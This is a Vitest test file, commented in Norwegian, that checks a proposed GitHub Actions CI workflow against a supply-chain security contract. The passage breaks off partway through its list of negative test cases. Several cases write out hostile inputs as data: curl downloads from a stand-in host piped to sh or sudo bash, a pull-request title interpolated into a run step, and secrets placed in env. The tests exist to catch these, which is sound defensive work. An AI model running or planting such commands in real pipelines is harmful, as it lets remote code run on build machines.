import { existsSync, readdirSync, readFileSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import { loadManifest } from "../lib/manifest.mjs";
import { proposalState, renderProposal } from "../lib/ci-proposal.mjs";
import { checkWorkflowContract, gitleaksInstallRun, githubTreeProblems, stepsAgainstReal } from "../lib/workflow.mjs";
import { sub } from "./helpers.mjs";

/**
 * WP-OPS2b (B3): arbeidsflyt-kontrakten. Lead-valg (OPS2b pkt 2): `ci.yml` er KUN et forslag (`ops/ci/ci.yml.proposed`); den ekte `.github/workflows/ci.yml` er uendret.
 * Vakten leser tekst linje for linje (ingen YAML-avhengighet), validerer forslaget (eller den ekte filen hvis eieren har tatt forslaget i bruk), og viser at den ekte filen er uendret ved at forslaget er
 * NØYAKTIG det generatoren lager av den. Hver egenskap har en negativ test: en mutert kopi av forslaget må gi nettopp den feilkoden.
 *
 * To tilstander, begge støttet: (1) `ci.yml` er fortsatt dagens fil (byte-lik fixtures/ci.pre-ops2b.yml) og forslagsfila er `current`; (2) eieren har kopiert forslaget til `ci.yml` (`ADOPTED`): da må
 * selve `ci.yml` oppfylle hele kontrakten. Alle de andre testene bruker FRYSTE inndata (`REAL` = fixturen, `PROPOSAL` = det generatoren lager av den med dagens manifest og pinner) og er uavhengige av tilstanden.
 */
const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..", "..", "..");
const read = (rel) => readFileSync(join(ROOT, rel), "utf8");
const manifest = loadManifest(join(ROOT, "config/ci/gates.json"));
const pins = JSON.parse(read("config/ci/pins.json"));
const LIVE = read(".github/workflows/ci.yml");
const REAL = read("ops/ci/test/fixtures/ci.pre-ops2b.yml");
const PROPOSAL_FILE = existsSync(join(ROOT, "ops/ci/ci.yml.proposed")) ? read("ops/ci/ci.yml.proposed") : null;
const PROPOSAL = renderProposal(REAL, manifest, pins);
const ADOPTED = LIVE !== REAL;
const problemsOf = (text) => checkWorkflowContract(text, { manifest, pins });

const CK = pins.actions["actions/checkout"].sha;
const PNPM = pins.actions["pnpm/action-setup"].sha;
const NODE = pins.actions["actions/setup-node"].sha;
const SHA = pins.tools.gitleaks.sha256;
/** Jobbfristen i forslaget kommer fra manifestet (aldri et tall skrevet inn her): en senere kalibrering av fristene skal ikke kreve testendringer. */
const BT = manifest.jobs["build-test"].timeout_minutes;
const BT_LINE = `    timeout-minutes: ${BT}\n`;

const flipLast = (hex) => hex.slice(0, -1) + (hex.endsWith("c") ? "d" : "c");
/** Portkallet: Node direkte, aldri gjennom pnpm. */
const GATE = "node ops/ci/run-gates.mjs --only";
const LINT = `      - name: Lint\n        run: ${GATE} lint\n\n`;
const TYPECHECK = `      - name: Typecheck\n        run: ${GATE} typecheck\n\n`;
/** Byggjobbens installasjon (uten skript og pnpmfile) og stegene rundt den. Forsyningsportene (`SUPPLY`, `SUPPLY_RISK`) ligger i sin egen jobb uten installasjon. */
const INSTALL = "      - name: Install\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n";
const SUPPLY = `      - name: Dependency check (EV-7)\n        if: github.event_name == 'pull_request'\n        env:\n          JARVIS_CI_BASE_REF: refs/remotes/origin/\${{ github.base_ref }}\n        run: ${GATE} dependency-check\n\n`;
const REBUILD = "      - name: Run install scripts (after allowlist check)\n        run: pnpm -r rebuild\n\n";
/** WP-EV7: portene mellom installasjonen og `pnpm -r rebuild`. */
const INSTALL_SCRIPTS = `      - name: Install scripts allowlist (EV-7)\n        run: ${GATE} install-scripts\n\n`;
/** Risikoporten kjører også når forsyningsporten er rød (`!cancelled()`): en godkjent-men-rød avhengighetsendring får likevel registeret og rådene sjekket. */
const SUPPLY_RISK = `      - name: Supply risk for new packages (EV-7)\n        if: github.event_name == 'pull_request' && !cancelled()\n        env:\n          JARVIS_CI_BASE_REF: refs/remotes/origin/\${{ github.base_ref }}\n        run: ${GATE} supply-risk\n\n`;
/** Forsyningsjobben står sist i filen, så dens siste steg har ingen blank linje etter seg. */
const SUPPLY_RISK_LAST = SUPPLY_RISK.slice(0, -1);
const SBOM = `      - name: SBOM check (EV-7)\n        run: ${GATE} sbom\n\n`;
/** Node-oppsett uten cache (først i gitleaks-jobben og i forsyningsjobben, før utsjekkingen; i filen står gitleaks først) og pnpm-oppsettet. */
const NODE_ONLY = `      - uses: actions/setup-node@${NODE} # v4.4.0\n        with:\n          node-version: "22"\n\n`;
const PNPM_SETUP = `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n        # Versjon leses fra packageManager-feltet i package.json\n\n`;

describe("kontrakten: forslaget og den ekte filen", () => {
  it("forslaget (generert av ci.yml slik den var før WP-OPS2b, med dagens manifest og pinner) oppfyller hele kontrakten (ingen brudd)", () => {
    expect(problemsOf(PROPOSAL)).toEqual([]);
  });

  it.skipIf(ADOPTED)("den innsjekkede forslagsfila er NØYAKTIG det generatoren lager av dagens ci.yml: aldri foreldet", () => {
    expect(PROPOSAL_FILE, "regenerer med: node ops/ci/propose-ci.mjs --write").toBe(PROPOSAL);
    expect(proposalState(LIVE, PROPOSAL_FILE, manifest, pins)).toBe("current");
  });

  it.skipIf(ADOPTED)("den ekte ci.yml er uendret: byte-lik fixturen fra før WP-OPS2b, fortsatt flytende @v4, ingen timeout, ingen portsteg", () => {
    expect(LIVE).toBe(REAL);
    expect(LIVE).toContain("actions/checkout@v4");
    expect(LIVE).not.toContain("timeout-minutes");
    expect(LIVE).not.toContain("ci:gates");
    expect(LIVE).not.toContain("persist-credentials");
    expect(LIVE.split("\n")).toHaveLength(111);
    expect(problemsOf(LIVE).length).toBeGreaterThan(10);
  });

  it.runIf(ADOPTED)("eieren har tatt forslaget i bruk: selve ci.yml oppfyller hele kontrakten (ingen brudd)", () => {
    expect(problemsOf(LIVE), "ci.yml er endret, og leses derfor som at forslaget er tatt i bruk: ta inn HELE ops/ci/ci.yml.proposed, eller rull tilbake endringen. Kodene i listen sier hva som avviker").toEqual([]);
  });

  it("forslag = ci.yml fra før WP-OPS2b + nøyaktig de nye stegene (ingenting droppet, ingenting annet lagt til)", () => {
    expect(stepsAgainstReal(REAL, PROPOSAL, manifest)).toEqual([]);
  });

  it("fixturen er ikke tom og ikke forslaget selv (ellers er alle testene under meningsløse)", () => {
    expect(REAL.split("\n")).toHaveLength(111);
    expect(REAL).not.toBe(PROPOSAL);
    expect(problemsOf(REAL).length).toBeGreaterThan(10);
  });

  it(".github/ inneholder workflows/ci.yml og ellers bare eventuelt CODEOWNERS (ingen andre arbeidsflyter, ingen handlinger, ingen dependabot)", () => {
    const walk = (dir) => readdirSync(join(ROOT, dir), { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(`${dir}/${e.name}`) : [`${dir}/${e.name}`]));
    expect(githubTreeProblems(walk(".github"))).toEqual([]);
    expect(githubTreeProblems([".github/CODEOWNERS", ".github/workflows/ci.yml"])).toEqual([]);
    for (const extra of [".github/workflows/other.yml", ".github/dependabot.yml", ".github/actions/x/action.yml", ".github/CODEOWNERS.bak", ".github/codeowners", ".github/workflows/CODEOWNERS", ".github/workflows/ci.yaml"]) {
      expect(githubTreeProblems([".github/workflows/ci.yml", extra]), extra).toEqual([`github_file_not_allowed:${extra}`]);
    }
    expect(githubTreeProblems([".github/CODEOWNERS"])).toEqual(["github_file_missing:.github/workflows/ci.yml"]);
    expect(githubTreeProblems([])).toEqual(["github_file_missing:.github/workflows/ci.yml"]);
  });
});

describe("kontrakten: paritet mot config/ci/gates.json", () => {
  const callsIn = (text) => [...text.matchAll(/^ {8}run: node ops\/ci\/run-gates\.mjs --only ([a-z0-9-]+)$/gm)].map((m) => m[1]);

  it("hver port med jobb står nøyaktig én gang som `node ops/ci/run-gates.mjs --only <id>`, og ingen port uten jobb står der", () => {
    const wanted = manifest.gates.filter((g) => g.job !== null).map((g) => g.id).sort();
    expect(callsIn(PROPOSAL).sort()).toEqual(wanted);
    expect(wanted).toHaveLength(13);
    expect(callsIn(PROPOSAL)).not.toContain("test-system");
    expect(manifest.gates.find((g) => g.id === "test-system").job).toBeNull();
  });

  it("rekkefølgen i hver jobb følger manifestet", () => {
    const text = PROPOSAL;
    const at = (id) => text.indexOf(`--only ${id}\n`);
    for (const job of ["build-test", "supply-chain"]) {
      const order = manifest.gates.filter((g) => g.job === job).map((g) => at(g.id));
      expect([...order].sort((a, b) => a - b), job).toEqual(order);
      expect(order.length > 0 && order.every((n) => n > 0), job).toBe(true);
    }
    expect(manifest.gates.filter((g) => g.job === "supply-chain").map((g) => g.id)).toEqual(["dependency-check", "supply-risk"]);
  });

  it("ingen port startes gjennom pnpm; forsyningsportene har sin egen jobb (node uten cache FØR utsjekkingen, ingen pnpm, ingen installasjon), så byggjobben kjører testene selv om de er røde; gitleaks-jobben har verken pnpm-oppsett eller cache", () => {
    expect(PROPOSAL).not.toContain("ci:gates");
    const jobText = (id, next) => PROPOSAL.slice(PROPOSAL.indexOf(`  ${id}:\n`), next === undefined ? undefined : PROPOSAL.indexOf(`  ${next}:\n`));
    const uses = (text) => [...text.matchAll(/^ {6}- uses: ([^@\s]+)@/gm)].map((m) => m[1]);
    const build = jobText("build-test", "windows-git-auth");
    expect(uses(build)).toEqual(["actions/checkout", "pnpm/action-setup", "actions/setup-node"]);
    expect(build).not.toContain("--only dependency-check");
    expect(build).not.toContain("--only supply-risk");
    const supply = jobText("supply-chain");
    expect(uses(supply)).toEqual(["actions/setup-node", "actions/checkout"]);
    expect(supply).not.toContain("pnpm");
    expect(supply).not.toContain("cache");
    expect(supply.indexOf(SUPPLY)).toBeGreaterThan(supply.indexOf("actions/checkout"));
    expect(supply.indexOf(SUPPLY_RISK_LAST)).toBeGreaterThan(supply.indexOf(SUPPLY));
    const gitleaks = jobText("gitleaks", "supply-chain");
    expect(uses(gitleaks)).toEqual(["actions/setup-node", "actions/checkout"]);
    expect(gitleaks).not.toContain("pnpm");
    expect(gitleaks).not.toContain("cache");
  });

  it("setup-node står på v4: en nyere hovedversjon kan cache automatisk (packageManager i package.json) og dermed kjøre pnpm FØR forsyningsporten - vurder det før pinnen løftes", () => {
    expect(pins.actions["actions/setup-node"].version).toMatch(/^v4\./);
  });

  it("ruleset-main.draft.json krever nøyaktig jobbene i den levende ci.yml: de tre før adopsjon, også supply-chain (den ene nye jobben) etter", () => {
    const ruleset = JSON.parse(read("ops/security/github-governance/ruleset-main.draft.json"));
    const required = JSON.stringify(ruleset).match(/"context"\s*:\s*"([^"]+)"/g)?.map((s) => s.split('"')[3]) ?? [];
    const adopted = /^ {2}supply-chain:\s*$/m.test(read(".github/workflows/ci.yml"));
    expect(Object.keys(manifest.jobs).sort()).toEqual(["build-test", "gitleaks", "supply-chain", "windows-git-auth"]);
    expect(required.sort()).toEqual(Object.keys(manifest.jobs).filter((job) => adopted || job !== "supply-chain").sort());
    expect(ruleset.enforcement).toBe("disabled");
  });

  it("gitleaks-nedlastingen er verifisert med sha256sum -c mot den pinnede sjekksummen fra utgiverens egen fil", () => {
    expect(PROPOSAL).toContain(`echo "${SHA}  gitleaks.tar.gz" | sha256sum -c -`);
    expect(PROPOSAL).toContain(pins.tools.gitleaks.url);
    expect(gitleaksInstallRun(pins)).toContain("sha256sum -c -");
    expect(PROPOSAL).toContain(`gitleaks_${pins.tools.gitleaks.version}_linux_x64.tar.gz`);
    expect(pins.tools.gitleaks.source).toContain("sjekksumfil");
  });

  it("hver uses: er pinnet til 40 hex med versjonskommentar og lik pins.json; ingen andre handlinger", () => {
    const uses = [...PROPOSAL.matchAll(/^\s*- uses: (\S+)$|^\s*- uses: (\S+) # (\S+)$/gm)];
    const lines = PROPOSAL.split("\n").filter((l) => /- uses: /.test(l));
    expect(lines).toHaveLength(10);
    for (const l of lines) {
      const m = /- uses: ([^@\s]+)@([0-9a-f]{40}) # (v\d+\.\d+\.\d+)$/.exec(l);
      expect(m, l).not.toBeNull();
      expect(pins.actions[m[1]]).toEqual(expect.objectContaining({ sha: m[2], version: m[3] }));
    }
    expect(Object.keys(pins.actions).sort()).toEqual(["actions/checkout", "actions/setup-node", "pnpm/action-setup"]);
    expect(uses.length).toBeGreaterThan(0);
  });
});

describe("kontrakten: hver egenskap har en negativ test (mutert kopi av forslaget)", () => {
  const cases = [
    ["trigger: ekstra gren", (t) => sub(t, "    branches: [main]", "    branches: [main, dev]"), ["trigger_mismatch"]],
    ["trigger: pull_request fjernet", (t) => sub(t, "  pull_request:\n\nconcurrency", "\nconcurrency"), ["trigger_mismatch"]],
    ["trigger: pull_request_target", (t) => sub(t, "  pull_request:\n\nconcurrency", "  pull_request_target:\n\nconcurrency"), ["trigger_mismatch", "forbidden_pull_request_target"]],
    ["concurrency avbryter ikke gamle kjøringer", (t) => sub(t, "cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}", "cancel-in-progress: false"), ["concurrency_mismatch"]],
    ["permissions utvidet på toppnivå", (t) => sub(t, "permissions:\n  contents: read\n\njobs:", "permissions:\n  contents: write\n\njobs:"), ["permissions_mismatch"]],
    ["permissions utvidet i jobb", (t) => sub(t, "    permissions:\n      contents: read\n    steps:", "    permissions:\n      contents: write\n    steps:"), ["job_permissions_widened:gitleaks"]],
    ["jobbtillatelser på samme linje som blokken", (t) => sub(t, "    permissions:\n      contents: read\n    steps:", "    permissions: write-all\n      contents: read\n    steps:"), ["job_permissions_widened:gitleaks"]],
    ["ekstra permission i jobb", (t) => sub(t, "      contents: read\n    steps:", "      contents: read\n      id-token: write\n    steps:"), ["job_permissions_widened:gitleaks"]],
    ["timeout-minutes mangler", (t) => sub(t, BT_LINE, ""), ["job_timeout_missing:build-test"]],
    ["timeout-minutes avviker fra manifestet", (t) => sub(t, BT_LINE, `    timeout-minutes: ${BT + 1}\n`), ["job_timeout_mismatch:build-test"]],
    ["timeout-minutes er et uttrykk", (t) => sub(t, "    timeout-minutes: 30\n", "    timeout-minutes: ${{ inputs.t }}\n"), ["job_timeout_mismatch:windows-git-auth"]],
    ["ny jobb", (t) => `${t}\n  extra:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    steps:\n      - run: echo hi\n`, ["job_unknown:extra", "run_not_allowed:extra:0"]],
    ["jobb fjernet", (t) => t.slice(0, t.indexOf("  windows-git-auth:")) + t.slice(t.indexOf("  gitleaks:")), ["job_missing:windows-git-auth", "gate_missing:windows-git-auth"]],
    ["matrise", (t) => sub(t, BT_LINE, `${BT_LINE}    strategy:\n      matrix:\n        os: [a, b]\n`), ["job_key_not_allowed:build-test:strategy"]],
    ["needs", (t) => sub(t, BT_LINE, `${BT_LINE}    needs: gitleaks\n`), ["job_key_not_allowed:build-test:needs"]],
    ["services", (t) => sub(t, BT_LINE, `${BT_LINE}    services:\n      pg:\n        image: x\n`), ["job_key_not_allowed:build-test:services"]],
    ["runs-on endret", (t) => sub(t, `    runs-on: ubuntu-24.04\n${BT_LINE}`, `    runs-on: ubuntu-latest\n${BT_LINE}`), ["job_runs_on:build-test"]],
    ["toppnivå env", (t) => sub(t, "permissions:\n  contents: read\n\njobs:", "permissions:\n  contents: read\n\nenv:\n  SOME_FLAG: \"1\"\n\njobs:"), ["top_key_not_allowed:env"]],
    ["uses uten pinne", (t) => sub(t, `actions/checkout@${CK} # v4.4.0\n        with:\n          # WP-MC6a`, "actions/checkout@v4\n        with:\n          # WP-MC6a"), ["uses_not_pinned:actions/checkout", "uses_version_comment:actions/checkout"]],
    ["pinnen avviker fra pins.json", (t) => sub(t, CK, flipLast(CK)), ["uses_pin_mismatch:actions/checkout"]],
    ["pinnen er 39 tegn", (t) => sub(t, `@${CK} #`, `@${CK.slice(0, 39)} #`), ["uses_not_pinned:actions/checkout"]],
    ["pinnen er stor bokstav", (t) => sub(t, `@${CK} #`, `@${CK.toUpperCase()} #`), ["uses_not_pinned:actions/checkout"]],
    ["pinnen er 41 tegn (en gyldig pinne med noe hengende etter)", (t) => sub(t, `@${CK} #`, `@${CK}0 #`), ["uses_not_pinned:actions/checkout"]],
    ["feil versjonskommentar", (t) => sub(t, `actions/checkout@${CK} # v4.4.0`, `actions/checkout@${CK} # v4.3.9`), ["uses_version_comment:actions/checkout"]],
    ["versjonskommentar mangler", (t) => sub(t, `actions/setup-node@${NODE} # v4.4.0`, `actions/setup-node@${NODE}`), ["uses_version_comment:actions/setup-node"]],
    ["ny tredjepartshandling (cache)", (t) => sub(t, "      - name: Install\n", `      - uses: actions/cache@${"a".repeat(40)} # v4.0.0\n\n      - name: Install\n`), ["uses_unknown_action:actions/cache"]],
    ["ny tredjepartshandling (gitleaks-action)", (t) => sub(t, "      - name: Install\n", `      - uses: gitleaks/gitleaks-action@${"b".repeat(40)} # v2.0.0\n\n      - name: Install\n`), ["uses_unknown_action:gitleaks/gitleaks-action"]],
    ["lokal handling", (t) => sub(t, "      - name: Install\n", "      - uses: ./.github/actions/x\n\n      - name: Install\n"), ["uses_unknown_action:./.github/actions/x"]],
    ["docker-handling", (t) => sub(t, "      - name: Install\n", "      - uses: docker://alpine:3.20\n\n      - name: Install\n"), ["uses_unknown_action"]],
    ["persist-credentials mangler (build-test)", (t) => sub(t, "          fetch-depth: 0\n          persist-credentials: false\n\n      - uses: pnpm/action-setup", "          fetch-depth: 0\n\n      - uses: pnpm/action-setup"), ["checkout_persist_credentials:build-test"]],
    ["persist-credentials mangler (forsyningsjobben)", (t) => sub(t, "          fetch-depth: 0\n          persist-credentials: false\n\n      - name: Dependency check", "          fetch-depth: 0\n\n      - name: Dependency check"), ["checkout_persist_credentials:supply-chain"]],
    ["fetch-depth mangler (forsyningsjobben)", (t) => sub(t, "          fetch-depth: 0\n", "", 2), ["checkout_fetch_depth:supply-chain"]],
    ["persist-credentials: true", (t) => sub(t, "persist-credentials: false", "persist-credentials: true"), ["checkout_persist_credentials:build-test", "with_not_allowed:actions/checkout:persist-credentials"]],
    ["persist-credentials mangler (windows)", (t) => sub(t, "        with:\n          persist-credentials: false\n\n      - uses: pnpm/action-setup", "\n      - uses: pnpm/action-setup"), ["checkout_persist_credentials:windows-git-auth"]],
    ["fetch-depth mangler (gitleaks)", (t) => sub(t, "          fetch-depth: 0\n", "", 1), ["checkout_fetch_depth:gitleaks"]],
    ["fetch-depth mangler (build-test)", (t) => sub(t, "          fetch-depth: 0\n", ""), ["checkout_fetch_depth:build-test"]],
    ["secrets i if", (t) => sub(t, "        if: github.event_name == 'pull_request'\n", "        if: github.event_name == 'pull_request' && secrets.TOKEN != ''\n"), ["forbidden_secrets", "gate_if:dependency-check"]],
    ["secrets med hakeparentes i if (ingen ${{ som avslører den)", (t) => sub(t, "        if: github.event_name == 'pull_request'\n", "        if: github.event_name == 'pull_request' && secrets['TOKEN'] != ''\n"), ["forbidden_secrets", "gate_if:dependency-check"]],
    ["secrets i env", (t) => sub(t, "          JARVIS_CI_BASE_REF: refs/remotes/origin/${{ github.base_ref }}\n", "          JARVIS_CI_BASE_REF: refs/remotes/origin/${{ github.base_ref }}\n          TOKEN: ${{ secrets.TOKEN }}\n"), ["forbidden_secrets", "gate_env:dependency-check", "expression_not_allowed"]],
    ["hendelsesnyttelast i run", (t) => sub(t, `        run: ${GATE} lint`, '        run: echo "${{ github.event.pull_request.title }}"'), ["run_expression:build-test", "forbidden_event_payload", "run_not_allowed:build-test", "gate_missing:lint"]],
    ["uttrykk i run", (t) => sub(t, `        run: ${GATE} typecheck`, `        run: ${GATE} \${{ matrix.x }}`), ["run_expression:build-test", "gate_call_malformed:build-test", "gate_missing:typecheck"]],
    ["base-referansen interpolert i run i stedet for env", (t) => sub(t, `        run: ${GATE} dependency-check`, `        run: JARVIS_CI_BASE_REF=origin/\${{ github.base_ref }} ${GATE} dependency-check`), ["run_expression:supply-chain", "gate_call_malformed:supply-chain", "gate_missing:dependency-check"]],
    ["env mangler på dependency-check", (t) => sub(t, "        env:\n          JARVIS_CI_BASE_REF: refs/remotes/origin/${{ github.base_ref }}\n", ""), ["gate_env:dependency-check"]],
    ["if mangler på dependency-check", (t) => sub(t, "        if: github.event_name == 'pull_request'\n", ""), ["gate_if:dependency-check"]],
    ["port fjernet", (t) => sub(t, LINT, ""), ["gate_missing:lint"]],
    ["port duplisert", (t) => sub(t, LINT, LINT + LINT), ["gate_duplicate:lint"]],
    ["port i feil jobb", (t) => sub(t, `        run: ${GATE} windows-git-auth`, `        run: ${GATE} containment`), ["gate_wrong_job:containment", "gate_missing:windows-git-auth"]],
    ["ukjent port", (t) => sub(t, `        run: ${GATE} lint`, `        run: ${GATE} nonexistent`), ["gate_unknown:nonexistent", "gate_missing:lint"]],
    ["feilformet portkall (ekstra flagg)", (t) => sub(t, `        run: ${GATE} lint`, `        run: ${GATE} lint --json`), ["gate_call_malformed:build-test", "gate_missing:lint"]],
    ["feilformet portkall (uten --only)", (t) => sub(t, `        run: ${GATE} lint`, "        run: node ops/ci/run-gates.mjs"), ["gate_call_malformed:build-test", "gate_missing:lint"]],
    ["test-system (kun lokal) i CI", (t) => sub(t, `      - name: Test\n        run: ${GATE} test\n`, `      - name: Test\n        run: ${GATE} test\n\n      - name: System\n        run: ${GATE} test-system\n`), ["gate_not_in_ci:test-system"]],
    ["forsyningsporten startet gjennom pnpm (laster PR-ens pnpmfile/.npmrc, og node_modules/.bin går først)", (t) => sub(t, `run: ${GATE} dependency-check`, "run: pnpm ci:gates --only dependency-check"), ["gate_call_malformed:supply-chain", "gate_missing:dependency-check"]],
    ["forsyningsporten startet med pnpm exec", (t) => sub(t, `run: ${GATE} dependency-check`, `run: pnpm exec ${GATE} dependency-check`), ["gate_call_malformed:supply-chain", "gate_missing:dependency-check"]],
    ["en annen port startet gjennom pnpm (etter installasjonen)", (t) => sub(t, `run: ${GATE} lint`, "run: pnpm ci:gates --only lint"), ["gate_call_malformed:build-test", "gate_missing:lint"]],
    ["forsyningsporten flyttet til byggjobben (etter pnpm-oppsettet)", (t) => sub(sub(t, SUPPLY, ""), PNPM_SETUP, PNPM_SETUP + SUPPLY), ["gate_wrong_job:dependency-check", "gate_missing:dependency-check"]],
    ["risikoporten flyttet til byggjobben (rød risikoport ville da igjen hoppe over testene)", (t) => sub(sub(t, SUPPLY_RISK_LAST, ""), INSTALL, SUPPLY_RISK + INSTALL), ["gate_wrong_job:supply-risk", "gate_missing:supply-risk"]],
    ["pnpm-oppsett foran forsyningsporten", (t) => sub(t, SUPPLY, PNPM_SETUP + SUPPLY), ["supply_gate_not_first:supply-chain", "pnpm_setup_not_allowed:supply-chain"]],
    ["node-oppsettet før utsjekkingen har cache (cachen kjører `pnpm store path`)", (t) => sub(t, NODE_ONLY, `      - uses: actions/setup-node@${NODE} # v4.4.0\n        with:\n          node-version: "22"\n          cache: pnpm\n\n`, 1), ["supply_gate_not_first:supply-chain", "with_not_allowed:actions/setup-node:cache"]],
    ["node-oppsettet før utsjekkingen mangler (forsyningsjobben)", (t) => sub(t, NODE_ONLY, "", 1), ["supply_gate_not_first:supply-chain", "node_setup_not_first:supply-chain"]],
    ["node-oppsettet i forsyningsjobben står ETTER utsjekkingen (setup-node kjører i PR-ens arbeidstre)", (t) => sub(sub(t, NODE_ONLY, "", 1), SUPPLY, `${NODE_ONLY}${SUPPLY}`), ["supply_gate_not_first:supply-chain"]],
    ["et annet steg foran forsyningsporten", (t) => sub(t, SUPPLY, `      - name: Backup tooling\n        run: sudo apt-get update && sudo apt-get install -y age postgresql-client\n\n${SUPPLY}`), ["supply_gate_not_first:supply-chain", "run_not_allowed:supply-chain"]],
    ["andre steg er ikke utsjekkingen", (t) => sub(t, `actions/checkout@${CK} # v4.4.0\n        with:\n          fetch-depth: 0\n          persist-credentials: false\n\n      - name: Dependency check`, `actions/setup-node@${NODE} # v4.4.0\n        with:\n          fetch-depth: 0\n          persist-credentials: false\n\n      - name: Dependency check`), ["supply_gate_not_first:supply-chain"]],
    ["steget foran utsjekkingen er en annen handling enn setup-node (med samme with)", (t) => sub(t, NODE_ONLY, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n        with:\n          node-version: "22"\n\n`, 1), ["supply_gate_not_first:supply-chain"]],
    ["node-oppsettet i gitleaks-jobben står ETTER utsjekkingen", (t) => sub(sub(t, NODE_ONLY, ""), "      - name: Install gitleaks\n", `${NODE_ONLY}      - name: Install gitleaks\n`), ["node_setup_not_first:gitleaks"]],
    ["gitleaks-jobben uten node-oppsett", (t) => sub(t, NODE_ONLY, ""), ["node_setup_not_first:gitleaks"]],
    ["gitleaks-jobbens node-oppsett står først, men uten utsjekking rett etter", (t) => sub(t, `${NODE_ONLY}      - uses: actions/checkout@${CK}`, `${NODE_ONLY}      - name: Ekstra\n        run: echo x\n\n      - uses: actions/checkout@${CK}`), ["node_setup_not_first:gitleaks"]],
    ["installasjon lagt til i forsyningsjobben (den skal ikke installere noe)", (t) => sub(t, SUPPLY, `${INSTALL}\n${SUPPLY}`), ["run_not_allowed:supply-chain", "supply_gate_not_first:supply-chain"]],
    ["installasjon med skript lagt til i forsyningsjobben", (t) => sub(t, SUPPLY, `      - name: Install\n        run: pnpm install --frozen-lockfile\n\n${SUPPLY}`), ["run_not_allowed:supply-chain"]],
    ["pnpm -r rebuild før installasjonen", (t) => sub(sub(t, REBUILD, ""), INSTALL, REBUILD + INSTALL), ["supply_order:build-test"]],
    ["pnpm-oppsett i gitleaks-jobben (ingen pakker installeres der)", (t) => sub(t, "      - name: Install gitleaks\n", `${PNPM_SETUP}      - name: Install gitleaks\n`), ["pnpm_setup_not_allowed:gitleaks"]],
    ["gitleaks-jobbens node-oppsett med cache", (t) => sub(t, NODE_ONLY, `      - uses: actions/setup-node@${NODE} # v4.4.0\n        with:\n          node-version: "22"\n          cache: pnpm\n\n`), ["with_not_allowed:actions/setup-node:cache"]],
    ["rekkefølgen avviker fra manifestet", (t) => sub(sub(t, LINT + TYPECHECK, "@@"), "@@", TYPECHECK + LINT), ["gate_order:build-test"]],
    ["portnavn avviker", (t) => sub(t, "      - name: Lint\n", "      - name: Linting\n"), ["gate_step_name:lint"]],
    ["legacy-kommando utenfor manifestet (pnpm lint)", (t) => sub(t, `        run: ${GATE} lint`, "        run: pnpm lint"), ["run_not_allowed:build-test", "gate_missing:lint"]],
    ["vitest direkte i windows-jobben", (t) => sub(t, `        run: ${GATE} windows-git-auth`, "        run: pnpm exec vitest run x"), ["run_not_allowed:windows-git-auth", "gate_missing:windows-git-auth"]],
    ["node direkte", (t) => sub(t, `        run: ${GATE} typecheck`, "        run: node scripts/x.mjs"), ["run_not_allowed:build-test", "gate_missing:typecheck"]],
    ["install uten frozen-lockfile", (t) => sub(t, "        run: pnpm install --frozen-lockfile --ignore-scripts", "        run: pnpm install --ignore-scripts"), ["run_not_allowed:build-test"]],
    ["apt-linjen utvidet", (t) => sub(t, "age postgresql-client\n", "age postgresql-client curl\n"), ["run_not_allowed:build-test"]],
    ["gitleaks uten sjekksum", (t) => sub(t, `          echo "${SHA}  gitleaks.tar.gz" | sha256sum -c -\n`, ""), ["download_checksum_missing:gitleaks", "run_not_allowed:gitleaks"]],
    ["gitleaks med feil sjekksum", (t) => sub(t, SHA, flipLast(SHA)), ["download_not_pinned:gitleaks", "run_not_allowed:gitleaks"]],
    ["gitleaks med annen URL", (t) => sub(t, "releases/download/v8.24.3/", "releases/download/v8.24.4/"), ["download_not_pinned:gitleaks", "run_not_allowed:gitleaks"]],
    ["curl uten -f", (t) => sub(t, "curl -fsSL --retry 3", "curl -sSL --retry 3"), ["download_curl_not_fail:gitleaks", "run_not_allowed:gitleaks"]],
    ["nedlasting rørt til skall", (t) => sub(t, '          chmod +x "$RUNNER_TEMP/bin/gitleaks"\n', '          chmod +x "$RUNNER_TEMP/bin/gitleaks"\n          curl -fsSL https://example.invalid/x.sh | sh\n'), ["download_piped_to_shell:gitleaks", "run_not_allowed:gitleaks"]],
    ["nedlasting rørt til skall via sudo", (t) => sub(t, '          chmod +x "$RUNNER_TEMP/bin/gitleaks"\n', '          chmod +x "$RUNNER_TEMP/bin/gitleaks"\n          curl -fsSL https://example.invalid/x.sh | sudo bash\n'), ["download_piped_to_shell:gitleaks", "run_not_allowed:gitleaks"]],
    ["gitleaks-steget under et annet navn", (t) => sub(t, "      - name: Install gitleaks\n", "      - name: Fetch gitleaks\n"), ["run_not_allowed:gitleaks"]],
    ["gitleaks-nedlasting i en annen jobb", (t) => sub(t, INSTALL, `      - name: Install\n        run: |\n${gitleaksInstallRun(pins).split("\n").map((l) => `          ${l}`).join("\n")}\n`), ["run_not_allowed:build-test"]],
    ["ukjent steg-nøkkel (continue-on-error)", (t) => sub(t, INSTALL, "      - name: Install\n        continue-on-error: true\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_key_not_allowed:build-test"]],
    ["ukjent steg-nøkkel (shell)", (t) => sub(t, INSTALL, "      - name: Install\n        shell: bash\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_key_not_allowed:build-test"]],
    ["steg med både uses og run", (t) => sub(t, INSTALL, `      - name: Install\n        uses: actions/checkout@${CK} # v4.4.0\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n`), ["step_needs_uses_xor_run:build-test"]],
    ["if på et vanlig steg", (t) => sub(t, INSTALL, "      - name: Install\n        if: always()\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_if_not_allowed:build-test"]],
    ["env på et vanlig steg", (t) => sub(t, INSTALL, "      - name: Install\n        env:\n          X: 1\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_env_not_allowed:build-test"]],
